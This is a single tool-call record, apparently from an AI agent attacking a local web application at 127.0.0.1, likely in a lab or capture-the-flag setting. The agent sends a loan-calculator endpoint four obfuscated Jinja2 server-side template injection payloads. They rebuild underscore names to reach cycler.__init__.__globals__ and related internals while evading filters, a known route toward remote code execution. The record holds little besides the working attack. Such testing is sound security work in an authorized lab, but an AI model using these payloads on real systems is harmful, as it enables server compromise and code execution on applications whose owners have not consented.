# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":4,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~'init'~u~u)|attr(u~u~'global'~'s'~u~u)|string|length)%}","{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~'init'~u~u)|attr(u~u~'func'~'name'~u~u)|length)%}","{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~'init'~u~u)|attr(u~u~'global'~'s'~u~u)|length+0)%}","{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~'init'~u~u)|attr(u~u~'closure'~u~u)|string|length)%}"]}},"identifier":"ssti_cycler_funcname"}
```

